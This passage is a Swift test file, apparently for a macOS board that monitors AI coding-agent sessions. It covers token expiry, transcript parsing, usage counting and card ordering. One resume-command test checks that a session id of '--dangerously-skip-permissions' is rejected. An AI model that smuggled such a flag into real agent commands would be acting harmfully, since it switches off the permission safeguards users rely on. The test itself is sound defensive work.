        // Ended (e.g. its terminal crashed): kept so it can be resumed in its tab, for a while.
        s.status = .ended
        #expect(Store.persistable(s, now: t0).terminal?.waveJWT == "secret")
        let late = t0.addingTimeInterval(SessionState.waveTokenTTL + 1)
        #expect(Store.persistable(s, now: late).terminal?.waveJWT == nil)
        #expect(Store.persistable(s, now: late).terminal?.waveBlockId == "b")
        // Looking at the card later does not extend it.
        s.reviewedAt = late
        #expect(Store.persistable(s, now: late).terminal?.waveJWT == nil)
        // Idle with its process gone: the same 24 h, never forever; live ones keep it.
        s.status = .idle
        #expect(!s.dropsWaveToken(now: late))
        #expect(s.dropsWaveToken(now: late, gone: true))
        #expect(!s.dropsWaveToken(now: t0, gone: true))
        s.status = .ended
        // Ended by the user on the board: dropped at once.
        s.dismissedAt = t0
        #expect(Store.persistable(s, now: t0).terminal?.waveJWT == nil)
    }

    @Test func deadProcessLeavesFinishedSessionsAndDropsDeadWaits() {
        var s = SessionState(agent: .claudeCode, sessionId: "x", at: t0)
        s.agentPid = 42
        // Idle or ended: the card stays what it was; clicking it offers to reopen.
        #expect(StuckDetector.evaluate(s, now: t0, config: StuckConfig(), isAlive: { _ in false }) == nil)
        s.status = .ended
        #expect(StuckDetector.evaluate(s, now: t0, config: StuckConfig(), isAlive: { _ in false }) == nil)
        // Waiting on the user with nobody left to answer: back to idle.
        s.status = .needsInput
        s.needsInputMessage = "Bash: ls"
        s.needsInputSince = t0
        let out = StuckDetector.evaluate(s, now: t0, config: StuckConfig(), isAlive: { _ in false })!
        // No result came of it, so it is not waiting for review either.
        #expect(out.status == .idle && out.needsInputMessage == nil && out.needsInputSince == nil && out.unreadSince == nil)
        #expect(StuckDetector.evaluate(s, now: t0, config: StuckConfig(), isAlive: { _ in true }) == nil)
    }

    @Test func resumeCommandPerAgent() {
        func cmd(_ a: AgentKind, _ id: String) -> String? { SessionState(agent: a, sessionId: id, at: t0).resumeCommand }
        #expect(cmd(.claudeCode, "abc") == "claude --resume 'abc'")
        #expect(cmd(.codex, "abc") == "codex resume 'abc'")
        #expect(cmd(.opencode, "ses_1") == "opencode --session 'ses_1'")
        #expect(cmd(.pi, "/s/it's.jsonl") == "pi --session '/s/it'\\''s.jsonl'")
        #expect(cmd(.gemini, "abc") == "gemini --resume 'abc'")
        #expect(cmd(.copilot, "abc") == "copilot --resume 'abc'")
        #expect(cmd(.claudeCode, "") == nil)
        #expect(cmd(.claudeCode, "--dangerously-skip-permissions") == nil)
    }
}

@Suite struct ReviewState {
    @Test func finishedTurnIsUnreadUntilNextPrompt() {
        let done = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), claude("Stop", [:], at: 1)])
        #expect(done.display == .review)
        #expect(done.unreadSince == t0.addingTimeInterval(1))
        let next = fold([claude("UserPromptSubmit", ["prompt": .string("y")], at: 2)], into: done)
        #expect(next.unreadSince == nil)
        #expect(next.display == .running)
        let ended = fold([claude("Stop", [:], at: 3), claude("SessionEnd", [:], at: 4)], into: next)
        #expect(ended.unreadSince == nil)
    }

    @Test func unhookedBusyToIdleIsUnread() {
        func snap(_ st: SessionStatus, _ at: TimeInterval) -> AgentEvent {
            AgentEvent(agent: .claudeCode, sessionId: "u", at: t0.addingTimeInterval(at), kind: .statusSnapshot(st))
        }
        var s = SessionReducer.apply(snap(.idle, 0), to: nil)
        #expect(s.display == .done)
        s = SessionReducer.apply(snap(.running, 1), to: s)
        s = SessionReducer.apply(snap(.idle, 2), to: s)
        #expect(s.display == .review)
        s = SessionReducer.apply(snap(.running, 3), to: s)
        #expect(s.unreadSince == nil)
    }

    @Test func oldStoredStateDecodes() throws {
        var s = SessionState(agent: .codex, sessionId: "o", at: t0)
        s.status = .idle
        var obj = try #require(JSONValue.parse(JSONEncoder().encode(s))?.object)
        obj["unreadSince"] = nil
        obj["peek"] = nil
        let back = try JSONDecoder().decode(SessionState.self, from: JSONEncoder().encode(JSONValue.object(obj)))
        #expect(back.display == .done)
    }
}

@Suite struct Transcript {
    private func lines(_ objs: [String]) -> Data { objs.joined(separator: "\n").data(using: .utf8)! }

    @Test func readsPromptReplyAndRecap() {
        let peek = TranscriptPeek.parse(lines([
            #"{"type":"user","message":{"role":"user","content":"old prompt"}}"#,
            #"{"type":"assistant","message":{"content":[{"type":"text","text":"old reply"}]}}"#,
            #"{"type":"system","subtype":"away_summary","content":"Goal: train v5."}"#,
            #"{"type":"user","message":{"role":"user","content":"why so slow?"}}"#,
            #"{"type":"assistant","message":{"content":[{"type":"tool_use","name":"Bash"}]}}"#,
            #"{"type":"user","message":{"content":[{"type":"tool_result","content":"ok"}]}}"#,
            #"{"type":"assistant","isSidechain":true,"message":{"content":[{"type":"text","text":"sub"}]}}"#,
            #"{"type":"assistant","message":{"content":[{"type":"text","text":"Use AMP."}]}}"#,
        ]))
        #expect(peek?.lastPrompt == "why so slow?")
        #expect(peek?.lastReply == "Use AMP.")
        #expect(peek?.recap == "Goal: train v5.")
    }

    @Test func replyBeforeLatestPromptIsDropped() {
        let peek = TranscriptPeek.parse(lines([
            #"{"type":"assistant","message":{"content":[{"type":"text","text":"old"}]}}"#,
            #"{"type":"user","message":{"role":"user","content":"new question"}}"#,
            "not json",
        ]))
        #expect(peek?.lastPrompt == "new question")
        #expect(peek?.lastReply == nil)
        #expect(TranscriptPeek.parse(Data()) == nil)
    }

    @Test func interruptMarkerIsNotThePrompt() {
        let peek = TranscriptPeek.parse(lines([
            #"{"type":"user","message":{"role":"user","content":"发版本"}}"#,
            #"{"type":"assistant","message":{"content":[{"type":"text","text":"先看看"}]}}"#,
            #"{"type":"user","message":{"role":"user","content":[{"type":"text","text":"[Request interrupted by user for tool use]"}]}}"#,
        ]))
        #expect(peek?.lastPrompt == "发版本" && peek?.lastReply == "先看看")
    }

    @Test func tornSessionFileReadsItsLeadingRecord() {
        let torn = Data(#"{"pid":1,"status":"idle","name":"a}b\"}"}us":"busy"}}"#.utf8)
        #expect(JSONValue.parse(torn) == nil)
        #expect(JSONValue.parseLeading(torn)?["status"]?.string == "idle")
        #expect(JSONValue.parseLeading(torn)?["name"]?.string == "a}b\"}")
        #expect(JSONValue.parseLeading(Data("}{".utf8)) == nil)
        #expect(JSONValue.parseLeading(Data(#"{"a":1"#.utf8)) == nil)
    }

    @Test func titleFallsBackToPeek() {
        var s = SessionState(agent: .claudeCode, sessionId: "p", at: t0)
        s.cwd = "/x/LY-Analysis"
        #expect(s.title == "LY-Analysis")
        s.peek = TranscriptPeek(lastPrompt: "训练感觉很慢", lastReply: "加 AMP")
        #expect(s.title == "训练感觉很慢")
        #expect(s.lastReply == "加 AMP")
    }
}

@Suite struct AskUserQuestionFlow {
    /// Claude sends PreToolUse, then PermissionRequest, then a generic Notification for a question.
    @Test func questionIsNotShownAsPermission() {
        let input: JSONValue = .object(["questions": .array([.object(["question": .string("TEC 驱动选哪种？")]),
                                                             .object(["question": .string("MCU？")])])])
        let s = fold([
            claude("UserPromptSubmit", ["prompt": .string("x")]),
            claude("PreToolUse", ["tool_name": .string("AskUserQuestion"), "tool_use_id": .string("q1"), "tool_input": input], at: 1),
            claude("PermissionRequest", ["tool_name": .string("AskUserQuestion"), "tool_input": input,
                                         Normalizer.awaitingKey: .bool(true)], at: 1),
            claude("Notification", ["notification_type": .string("permission_prompt"),
                                    "message": .string("Claude needs your permission")], at: 2),
        ])
        #expect(s.status == .needsInput)
        #expect(s.pendingPermission == nil)
        #expect(s.needsInputMessage == "TEC 驱动选哪种？ (2 questions)")
    }

    @Test func genericNoticeStillFlagsOtherwise() {
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("x")]),
                      claude("Notification", ["message": .string("Claude needs your permission")], at: 1)])
        #expect(s.status == .needsInput)
        #expect(s.needsInputMessage == "Claude needs your permission")
    }
}

@Suite struct BoardLayout {
    private func s(_ id: String, _ dir: String, _ start: TimeInterval) -> SessionState {
        var x = SessionState(agent: .claudeCode, sessionId: id, at: t0.addingTimeInterval(start))
        x.projectDir = dir
        x.cwd = dir + "/sub"
        x.status = .running
        return x
    }

    private func ids(_ l: [SessionState], _ order: [String] = []) -> [String] {
        Board.ordered(l, manualOrder: order).map(\.sessionId)
    }

    @Test func startOrderNoGrouping() {
        let list = [s("c", "/p/B", 3), s("a", "/p/A", 1), s("b", "/p/B", 2), s("d", "/p/A", 4)]
        #expect(ids(list) == ["a", "b", "c", "d"])
    }

    @Test func manualOrderWinsAndNewcomersAppend() {
        let list = [s("a", "/A", 1), s("b", "/B", 2), s("c", "/C", 3)]
        let flat = Board.ordered(list, manualOrder: []).map(\.id)
        let order = Board.move(["claude-code:c"], before: "claude-code:a", board: flat, manualOrder: ["claude-code:gone"])
        #expect(order == ["claude-code:c", "claude-code:a", "claude-code:b", "claude-code:gone"])
        #expect(ids(list + [s("n", "/N", 0)], order) == ["c", "a", "b", "n"])
        #expect(Board.move(["claude-code:c"], before: nil, board: flat, manualOrder: []).last == "claude-code:c")
    }

    @Test func statusTiersComeFirst() {
        var r = s("r", "/R", 1); r.status = .running
        var v = s("v", "/V", 2); v.status = .idle; v.unreadSince = t0
        var d = s("d", "/D", 0); d.status = .idle
        var a = s("a", "/A", 3); a.status = .needsInput
        var r2 = s("r2", "/V", 4); r2.status = .running
        #expect(ids([r, v, d, a, r2]) == ["a", "v", "r", "r2", "d"])
        // Manual order still decides within a tier.
        var r3 = s("r3", "/R3", 5); r3.status = .running
        #expect(ids([r, r3], ["claude-code:r3"]) == ["r3", "r"])
    }

    @Test func finishedSessionsFreshestFirst() {
        func done(_ id: String, event: TimeInterval, click: TimeInterval?) -> SessionState {
            var x = s(id, "/" + id, 0)
            x.status = .idle
            x.unreadSince = t0
            x.lastEventAt = t0.addingTimeInterval(event)
            x.reviewedAt = click.map { t0.addingTimeInterval($0) }
            return x
        }
        let old = done("old", event: 10, click: nil)
        let new = done("new", event: 20, click: nil)
        let clicked = done("clicked", event: 5, click: 30)
        // A click makes a session fresh again; manual order does not override freshness here.
        #expect(ids([old, new, clicked], ["claude-code:old"]) == ["clicked", "new", "old"])
        var seen = done("seen", event: 1, click: 40); seen.unreadSince = nil
        var seen2 = done("seen2", event: 50, click: nil); seen2.unreadSince = nil
        #expect(ids([seen, seen2, old]) == ["old", "seen2", "seen"])
    }

    @Test func pinnedSitAboveEveryStatus() {
        var w = s("w", "/W", 1); w.status = .needsInput
        var f = s("f", "/F", 2); f.status = .idle
        let r = s("r", "/R", 3)
        #expect(ids([w, f, r]) == ["w", "r", "f"])
        // Newest pin first, then the usual order.
        #expect(Board.ordered([w, f, r], manualOrder: [], pinned: ["claude-code:r", "claude-code:f"]).map(\.sessionId) == ["r", "f", "w"])
    }

    @Test func lanesAreThePinsOrOneStatus() {
        var w = s("w", "/W", 1); w.status = .needsInput
        var f = s("f", "/F", 2); f.status = .idle
        var g = s("g", "/G", 3); g.status = .idle
        let r = s("r", "/R", 4), p = s("p", "/P", 5)
        let board = Board.ordered([w, f, g, r, p], manualOrder: [], pinned: ["claude-code:p"])
        // The two finished ones, freshest first.
        #expect(Board.lane(of: "claude-code:f", board: board, pinned: ["claude-code:p"]) == ["claude-code:g", "claude-code:f"])
        #expect(Board.lane(of: "claude-code:r", board: board, pinned: ["claude-code:p"]) == ["claude-code:r"])
        #expect(Board.lane(of: "claude-code:p", board: board, pinned: ["claude-code:p"]) == ["claude-code:p"])
        #expect(Board.lane(of: "claude-code:gone", board: board, pinned: []) == [])
    }

    @Test func draggedFinishedSessionKeepsItsPlaceUntilActive() {
        func done(_ id: String, event: TimeInterval) -> SessionState {
            var x = s(id, "/" + id, 0)
            x.status = .idle
            x.lastEventAt = t0.addingTimeInterval(event)
            return x
        }
        let a = done("a", event: 30), b = done("b", event: 20), c = done("c", event: 10)
        #expect(ids([a, b, c]) == ["a", "b", "c"])
        // c dragged between a and b.
        let now = t0.addingTimeInterval(100)
        let placed = ["claude-code:c": Board.placement(between: a.quietSince, and: b.quietSince, now: now)]
        func order(_ l: [SessionState]) -> [String] { Board.ordered(l, manualOrder: [], placed: placed).map(\.sessionId) }
        #expect(order([a, b, c]) == ["a", "c", "b"])
        // Dragged to either end.
        #expect(Board.placement(between: nil, and: a.quietSince, now: now).key > a.quietSince)
        #expect(Board.placement(between: c.quietSince, and: nil, now: now).key < c.quietSince)
        // A newcomer is fresher than every placed card; activity after the drag frees c again.
        let n = done("n", event: 90)
        #expect(order([a, b, c, n]) == ["n", "a", "c", "b"])
        var active = c; active.lastEventAt = t0.addingTimeInterval(110)
        #expect(order([a, b, active, n]) == ["c", "n", "a", "b"])
    }

    @Test func customNameWinsTitle() {
        var x = s("x", "/X", 0)
        x.peek = TranscriptPeek(); x.peek?.title = "agent title"
        #expect(x.title == "agent title")
        x.customName = "我的名字"
        #expect(x.title == "我的名字")
        x.customName = ""
        #expect(x.title == "agent title")
    }

    @Test func groupFollowsStartDirNotCd() {
        let e = AgentEvent(agent: .claudeCode, sessionId: "x", at: t0, kind: .sessionStart, cwd: "/p/A")
        var st = SessionReducer.apply(e, to: nil)
        st = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "x", at: t0, kind: .sessionStart, cwd: "/p/A/deep"), to: st)
        #expect(st.projectName == "A")
    }
}

@Suite struct Titles {
    @Test func agentTitleThenFirstPromptLine() {
        let lines = [#"{"type":"ai-title","aiTitle":"跨 harness 监控托盘"}"#, #"{"type":"custom-title","customTitle":"我的名字"}"#,
                     #"{"type":"ai-title","aiTitle":"newer ai"}"#].joined(separator: "\n")
        #expect(TranscriptPeek.titles(Data(lines.utf8)) == "我的名字")
        var x = SessionState(agent: .claudeCode, sessionId: "t", at: t0)
        x.turns = [Turn(id: 1, prompt: "修一下登录页的样式问题\n第二行细节", startedAt: t0, toolCount: 0)]
        #expect(x.title == "修一下登录页的样式问题")
        x.peek = TranscriptPeek(title: "登录页样式")
        #expect(x.title == "登录页样式")
    }
}

@Suite struct UsageTallies {
    private func tmp(_ s: String) -> URL {
        let u = FileManager.default.temporaryDirectory.appendingPathComponent("yaak-tally-\(UUID().uuidString).jsonl")
        try? Data(s.utf8).write(to: u)
        return u
    }

    @Test func claudeDedupesMessageUsageAndTracksReply() throws {
        let lines = [
            #"{"type":"user","message":{"role":"user","content":"做点事"}}"#,
            #"{"type":"assistant","message":{"id":"m1","content":[{"type":"text","text":"先看看"}],"usage":{"input_tokens":10,"cache_read_input_tokens":100,"cache_creation_input_tokens":5,"output_tokens":3}}}"#,
            #"{"type":"assistant","message":{"id":"m1","content":[{"type":"tool_use","id":"t1","name":"Bash","input":{}}],"usage":{"input_tokens":10,"cache_read_input_tokens":100,"cache_creation_input_tokens":5,"output_tokens":3}}}"#,
            #"{"type":"user","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"t1","content":"ok"}]}}"#,
            #"{"type":"assistant","isSidechain":true,"message":{"id":"s1","content":[{"type":"text","text":"side"}],"usage":{"input_tokens":999,"output_tokens":999}}}"#,
            #"{"type":"assistant","message":{"id":"m2","content":[{"type":"text","text":"做完了"}],"usage":{"input_tokens":2,"cache_read_input_tokens":120,"cache_creation_input_tokens":0,"output_tokens":7}}}"#,
        ]
        let url = tmp(lines.joined(separator: "\n") + "\n")
        var t = TranscriptTally(format: .claude)
        let first = t.update(from: url)
        #expect(first)
        #expect(t.usage.input == 12 && t.usage.output == 10 && t.usage.cacheRead == 220 && t.usage.cacheWrite == 5)
        #expect(t.usage.context == 122)
        #expect(t.usage.toolCalls == 1 && t.usage.tools["Bash"] == 1)
        #expect(t.lastReply == "做完了")
        // A partial line waits; a new prompt clears the reply.
        let h = try FileHandle(forWritingTo: url)
        h.seekToEndOfFile()
        h.write(Data(#"{"type":"user","message":{"role":"user","content":"下一个"}}"#.utf8))
        let partial = t.update(from: url)
        #expect(!partial)
        h.write(Data("\n".utf8))
        try h.close()
        let rest = t.update(from: url)
        #expect(rest)
        #expect(t.lastReply == nil && t.usage.output == 10)
    }

    @Test func transcriptListsTasksThatEnded() {
        func notice(_ id: String, _ body: String) -> String {
            let text = "<task-notification>\n<task-id>\(id)</task-id>\n\(body)\n</task-notification>"
            return String(data: try! JSONEncoder().encode(JSONValue.object(["type": .string("user"), "message": .object(["role": .string("user"), "content": .string(text)])])), encoding: .utf8)!
        }
        let lines = [
            notice("m1", "<summary>Monitor event: \"w\"</summary>\n<event>[Monitor expired after 30m with no events delivered.]</event>"),
            notice("m2", "<summary>Monitor event: \"w\"</summary>\n<event>line 3</event>"),
            notice("a1", "<status>completed</status>"),
            notice("b1", "<status>failed</status>"),
            #"{"type":"queue-operation","operation":"enqueue","content":"<task-notification>\n<task-id>q1</task-id>\n<event>[Monitor expired after 30m]</event>\n</task-notification>"}"#,
            // SendMessage brings a1 back.
            #"{"type":"user","message":{"content":[{"type":"tool_result","tool_use_id":"t9","content":"ok"}]},"toolUseResult":{"success":true,"resumedAgentId":"a1"}}"#,
        ]
        let url = tmp(lines.joined(separator: "\n") + "\n")
        defer { try? FileManager.default.removeItem(at: url) }
        var t = TranscriptTally(format: .claude)
        t.update(from: url)
        #expect(t.endedTasks == ["m1", "b1", "q1"])
    }

    @Test func modificationDateFollowsWritesOnAKeptURL() throws {
        // The usage tracker keeps one URL per transcript; a cached mtime froze the tokens at 0.
        let url = tmp("a\n")
        try FileManager.default.setAttributes([.modificationDate: Date(timeIntervalSince1970: 1_000)], ofItemAtPath: url.path)
        #expect(url.currentModificationDate == Date(timeIntervalSince1970: 1_000))
        try FileManager.default.setAttributes([.modificationDate: Date(timeIntervalSince1970: 2_000)], ofItemAtPath: url.path)
        #expect(url.currentModificationDate == Date(timeIntervalSince1970: 2_000))
    }

    @Test func lineLongerThanAChunkIsSkipped() throws {
        // An image or huge tool result on one line must not hold up the lines after it.
        let huge = #"{"type":"user","message":{"content":[{"type":"tool_result","content":""# +
            String(repeating: "x", count: TranscriptTally.chunk + 100) + "\"}]}}\n"
        let reply = #"{"type":"assistant","message":{"id":"m9","content":[{"type":"text","text":"之后"}],"usage":{"output_tokens":4}}}"# + "\n"
        let url = tmp(huge + reply)
        defer { try? FileManager.default.removeItem(at: url) }
        var t = TranscriptTally(format: .claude)
        let read = t.update(from: url)
        #expect(read)
        #expect(t.lastReply == "之后" && t.usage.output == 4)
        #expect(t.offset == UInt64(Data((huge + reply).utf8).count))
    }

    @Test func codexCumulativeTokensAndReply() {
        let lines = [
            #"{"type":"event_msg","payload":{"type":"task_started"}}"#,
            #"{"type":"response_item","payload":{"type":"function_call","name":"exec_command","arguments":"{}"}}"#,
            #"{"type":"response_item","payload":{"type":"message","role":"assistant","content":[{"type":"output_text","text":"结论在这"}]}}"#,
            #"{"type":"event_msg","payload":{"type":"token_count","info":{"total_token_usage":{"input_tokens":1000,"cached_input_tokens":800,"output_tokens":50},"last_token_usage":{"input_tokens":300},"model_context_window":258400}}}"#,
        ]
        var t = TranscriptTally(format: .codex)
        t.consume(Data(lines.joined(separator: "\n").utf8))
        #expect(t.usage.input == 200 && t.usage.cacheRead == 800 && t.usage.output == 50)
        #expect(t.usage.context == 300 && t.usage.contextWindow == 258400)
        #expect(t.usage.toolCalls == 1 && t.lastReply == "结论在这")
        t.consume(Data(#"{"type":"event_msg","payload":{"type":"task_started"}}"#.utf8))
        #expect(t.lastReply == nil)
    }

    @Test func interruptMarkers() {
        var c = TranscriptTally(format: .claude)
        c.consume(Data([
            #"{"type":"user","timestamp":"2026-11-13T08:00:01.500Z","message":{"role":"user","content":[{"type":"text","text":"[Request interrupted by user]"}]}}"#,
            #"{"type":"user","timestamp":"2026-11-13T08:00:05Z","message":{"role":"user","content":"[Request interrupted by user for tool use]"}}"#,
            #"{"type":"user","timestamp":"2026-11-13T08:00:09Z","interruptedByShutdown":true,"message":{"role":"user","content":[{"type":"text","text":"[Request interrupted by user for tool use]"}]}}"#,
            #"{"type":"user","isSidechain":true,"timestamp":"2026-11-13T08:00:10Z","message":{"role":"user","content":[{"type":"text","text":"[Request interrupted by user]"}]}}"#,
        ].joined(separator: "\n").utf8))
        #expect(c.interrupts.map(\.timeIntervalSince1970) == [1_794_556_801.5, 1_794_556_805])
        var x = TranscriptTally(format: .codex)
        x.consume(Data([
            #"{"timestamp":"2026-11-13T08:00:01.000Z","type":"event_msg","payload":{"type":"turn_aborted","turn_id":"t1","reason":"interrupted"}}"#,
            #"{"timestamp":"2026-11-13T08:00:02.000Z","type":"event_msg","payload":{"type":"turn_aborted","turn_id":"t2","reason":"replaced"}}"#,
        ].joined(separator: "\n").utf8))
        #expect(x.interrupts.map(\.timeIntervalSince1970) == [1_794_556_801])
        // Quoted in a tool result or a prompt, it is not one.
        var q = TranscriptTally(format: .claude)
        q.consume(Data([
            #"{"type":"user","timestamp":"2026-11-13T08:00:01Z","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"u1","content":"if line.has(\"[Request interrupted by user\")"}]}}"#,
            #"{"type":"user","timestamp":"2026-11-13T08:00:02Z","message":{"role":"user","content":"why do I see [Request interrupted by user] here?"}}"#,
        ].joined(separator: "\n").utf8))
        #expect(q.interrupts.isEmpty && q.finishedTools.map(\.id) == ["u1"])
    }

    @Test func newPromptDropsStaleReply() {
        var s = SessionState(agent: .claudeCode, sessionId: "r", at: t0)
        s.peek = TranscriptPeek(lastReply: "旧回复", title: "T")
        s = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "r", at: t0, kind: .promptSubmitted("新")), to: s)
        #expect(s.lastReply == nil && s.title == "T")
    }
}

@Suite struct TranscriptToolResults {
    @Test func collectsFinishedToolIds() {
        var t = TranscriptTally(format: .claude)
        let lines = [
            #"{"type":"assistant","message":{"id":"m1","content":[{"type":"tool_use","id":"toolu_a","name":"Bash"},{"type":"tool_use","id":"toolu_b","name":"Bash"}]}}"#,
            #"{"type":"user","message":{"content":[{"tool_use_id":"toolu_a","type":"tool_result","content":"Exit code 1","is_error":true}]}}"#,
            #"{"type":"user","message":{"content":[{"tool_use_id":"toolu_b","type":"tool_result","content":"ok"}]}}"#,
        ]
        t.consume(Data((lines.joined(separator: "\n") + "\n").utf8))
        #expect(t.finishedTools.map(\.id) == ["toolu_a", "toolu_b"])
        #expect(t.finishedTools.map(\.failed) == [true, false])
        #expect(t.usage.toolCalls == 2)
    }
}

@Suite struct SubagentLinks {
    private func file(_ text: String) throws -> URL {
        let u = FileManager.default.temporaryDirectory.appendingPathComponent("yaak-link-\(UUID().uuidString).jsonl")
        try text.write(to: u, atomically: true, encoding: .utf8)
        return u
    }

    @Test func readsPiParentFromHeader() throws {
        let u = try file(#"{"type":"session","version":3,"id":"c","cwd":"/x","parentSession":"/s/parent.jsonl"}"# + "\n" +
                         #"{"type":"model_change","id":"1"}"# + "\n")
        defer { try? FileManager.default.removeItem(at: u) }
        #expect(SubagentLink.header(transcript: u)?.parentSession == "/s/parent.jsonl")
    }

    @Test func topLevelSessionHasNoParent() throws {
        let u = try file(#"{"type":"session","version":3,"id":"p","cwd":"/x"}"# + "\n")
        defer { try? FileManager.default.removeItem(at: u) }
        let h = SubagentLink.header(transcript: u)
        #expect(h != nil && h?.parentSession == nil)
    }

    @Test func unwrittenHeaderIsRetried() throws {
        // No file yet, or the first line still being written: nil, so the caller looks again.
        let u = try file(#"{"type":"session","version":3,"id":"c","parentSe"#)
        defer { try? FileManager.default.removeItem(at: u) }
        #expect(SubagentLink.header(transcript: u.appendingPathExtension("missing")) == nil)
        #expect(SubagentLink.header(transcript: u) == nil)
        try (#"{"type":"session","version":3,"id":"c","parentSession":"/s/p.jsonl"}"# + "\n")
            .write(to: u, atomically: true, encoding: .utf8)
        #expect(SubagentLink.header(transcript: u)?.parentSession == "/s/p.jsonl")
    }
}

@Suite struct Dismissal {
    let t0 = Date(timeIntervalSince1970: 1_000)
    private func ev(_ k: AgentEvent.Kind, _ dt: TimeInterval) -> AgentEvent {
        AgentEvent(agent: .claudeCode, sessionId: "d", at: t0.addingTimeInterval(dt), kind: k)
    }

    @Test func endedSessionStaysAwayUntilItNeedsTheUser() {
        var s = SessionReducer.apply(ev(.promptSubmitted("go"), 0), to: nil)
        s.dismissedAt = t0
        // The turn it was in carries on and finishes: still dismissed.
        s = SessionReducer.apply(ev(.toolStart(id: "1", name: "Bash", input: .null), 1), to: s)
        s = SessionReducer.apply(ev(.turnEnd(lastMessage: "ok"), 2), to: s)
        #expect(s.dismissedAt != nil)
        // It asks for input: back.
        s.dismissedAt = t0
        s = SessionReducer.apply(ev(.needsInput("?"), 3), to: s)
        #expect(s.dismissedAt == nil)
        // A new prompt: back.
        s.dismissedAt = t0
        s = SessionReducer.apply(ev(.promptSubmitted("again"), 4), to: s)
        #expect(s.dismissedAt == nil)
    }

    @Test func unhookedSnapshotsDoNotReviveIdleSession() {
        var s = SessionReducer.apply(ev(.statusSnapshot(.idle), 0), to: nil)
        s.dismissedAt = t0
        s = SessionReducer.apply(ev(.statusSnapshot(.idle), 5), to: s)
        #expect(s.dismissedAt != nil)
        s = SessionReducer.apply(ev(.statusSnapshot(.running), 6), to: s)
        #expect(s.dismissedAt == nil)
    }

    @Test func agentExitIsNotTheEndForTheUser() {
        var s = SessionReducer.apply(ev(.promptSubmitted("go"), 0), to: nil)
        s = SessionReducer.apply(ev(.turnEnd(lastMessage: "ok"), 1), to: s)
        s = SessionReducer.apply(ev(.sessionEnd, 2), to: s)
        #expect(s.status == .ended && s.display == .done)
    }

    @Test func sessionCountsAsStartedFromItsFirstMessage() {
        var s = SessionReducer.apply(ev(.sessionStart, 0), to: nil)
        #expect(s.isUnstarted)
        // Exiting without a message: still nothing to show.
        #expect(SessionReducer.apply(ev(.sessionEnd, 1), to: s).isUnstarted)
        s = SessionReducer.apply(ev(.promptSubmitted("go"), 1), to: s)
        #expect(!s.isUnstarted)
        s = SessionReducer.apply(ev(.sessionEnd, 2), to: s)
        #expect(!s.isUnstarted)
        // Sessions known only from session files are not judged by hooks.
        #expect(!SessionReducer.apply(ev(.statusSnapshot(.idle), 0), to: nil).isUnstarted)
    }

    @Test func endedFinishedSessionShowsEndedNotReviewed() {
        var s = SessionReducer.apply(ev(.promptSubmitted("go"), 0), to: nil)
        s = SessionReducer.apply(ev(.turnEnd(lastMessage: "ok"), 1), to: s)
        #expect(s.display == .review)
        s.dismissedAt = t0
        s.unreadSince = nil
        #expect(s.display == .ended)
        // A title arriving later does not bring it back.
        s = SessionReducer.apply(ev(.titleChanged("Named"), 2), to: s)
        #expect(s.dismissedAt != nil && s.display == .ended)
    }
}

@Suite struct AttentionTests {
    private func waiting() -> SessionState {
        fold([
            claude("UserPromptSubmit", ["prompt": .string("go")]),
            claude("Notification", ["message": .string("Claude needs your permission"),
                                    "notification_type": .string("permission_prompt")], at: 10),
        ])
    }

    @Test func flashesAfterThirtySecondsUnlessClicked() {
        let s = waiting()
        #expect(s.status == .needsInput)
        #expect(s.needsInputSince == t0.addingTimeInterval(10))
        #expect(!Attention.flashes(s, acknowledged: nil, now: t0.addingTimeInterval(39)))
        #expect(Attention.flashes(s, acknowledged: nil, now: t0.addingTimeInterval(41)))
        // Clicked after it started waiting: no flash. Clicked before: still flashes.
        #expect(!Attention.flashes(s, acknowledged: t0.addingTimeInterval(20), now: t0.addingTimeInterval(60)))
        #expect(Attention.flashes(s, acknowledged: t0.addingTimeInterval(5), now: t0.addingTimeInterval(60)))
    }

    @Test func unreviewedTurnFlashesAfterTenMinutesAtTheMac() {
        var s = fold([claude("UserPromptSubmit", ["prompt": .string("go")]), claude("Stop", at: 1)])
        #expect(s.display == .review)
        let end = s.lastEventAt
        func at(_ m: Double, back: Date? = .distantPast) -> Bool {
            Attention.reviewFlashes(s, presentSince: back, now: end.addingTimeInterval(m * 60))
        }
        #expect(!at(9))
        #expect(at(11))
        // Away now: no flash. Back 5 minutes ago: the clock starts again from then.
        #expect(!at(30, back: nil))
        #expect(!at(30, back: end.addingTimeInterval(25 * 60)))
        #expect(at(36, back: end.addingTimeInterval(25 * 60)))
        // Opened: reviewed, no flash.
        s.unreadSince = nil
        #expect(!at(30))
    }

    @Test func reviewedTurnCanBeMarkedToReviewAgain() {
        var s = fold([claude("UserPromptSubmit", ["prompt": .string("go")]), claude("Stop", at: 1)])
        let end = s.lastEventAt
        // Still to review: nothing to mark.
        s.markUnread(at: end.addingTimeInterval(5))
        #expect(s.markedUnreadAt == nil)
        s.unreadSince = nil
        #expect(s.display == .done)
        let mark = end.addingTimeInterval(60)
        s.markUnread(at: mark)
        #expect(s.display == .review && s.heldUnread)
        // Its flash clock starts at the mark, not at the turn's end.
        #expect(!Attention.reviewFlashes(s, presentSince: .distantPast, now: mark.addingTimeInterval(9 * 60)))
        #expect(Attention.reviewFlashes(s, presentSince: .distantPast, now: mark.addingTimeInterval(11 * 60)))
        // The next finished turn is an ordinary one to review again.
        s = fold([claude("UserPromptSubmit", ["prompt": .string("more")], at: 100), claude("Stop", at: 101)], into: s)
        #expect(s.display == .review && !s.heldUnread)
    }

    @Test func waitingSinceClearsWhenItMovesOn() {
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("next")], at: 50)], into: waiting())
        #expect(s.status == .running)
        #expect(s.needsInputSince == nil)
    }

    @Test func staleBlueRisesToTheMiddleThenFades() {
        var s = fold([claude("UserPromptSubmit", ["prompt": .string("go")]), claude("Stop", at: 1)])
        s.unreadSince = nil  // reviewed
        #expect(s.display == .done)
        let end = s.lastEventAt, linger: TimeInterval = 8 * 3600
        func at(_ m: Double) -> Double { Attention.staleness(s, linger: linger, now: end.addingTimeInterval(m * 60)) }
        #expect(at(5) == 0)
        #expect(at(10) == 0)
        #expect(at(60) > 0 && at(60) < at(120))
        #expect(abs(at(245) - 1) < 1e-9)  // (10 + 480) / 2 minutes
        #expect(at(400) < at(300))
        #expect(at(480) == 0)
        // Not yet reviewed: green "to review", not blue.
        s.unreadSince = end
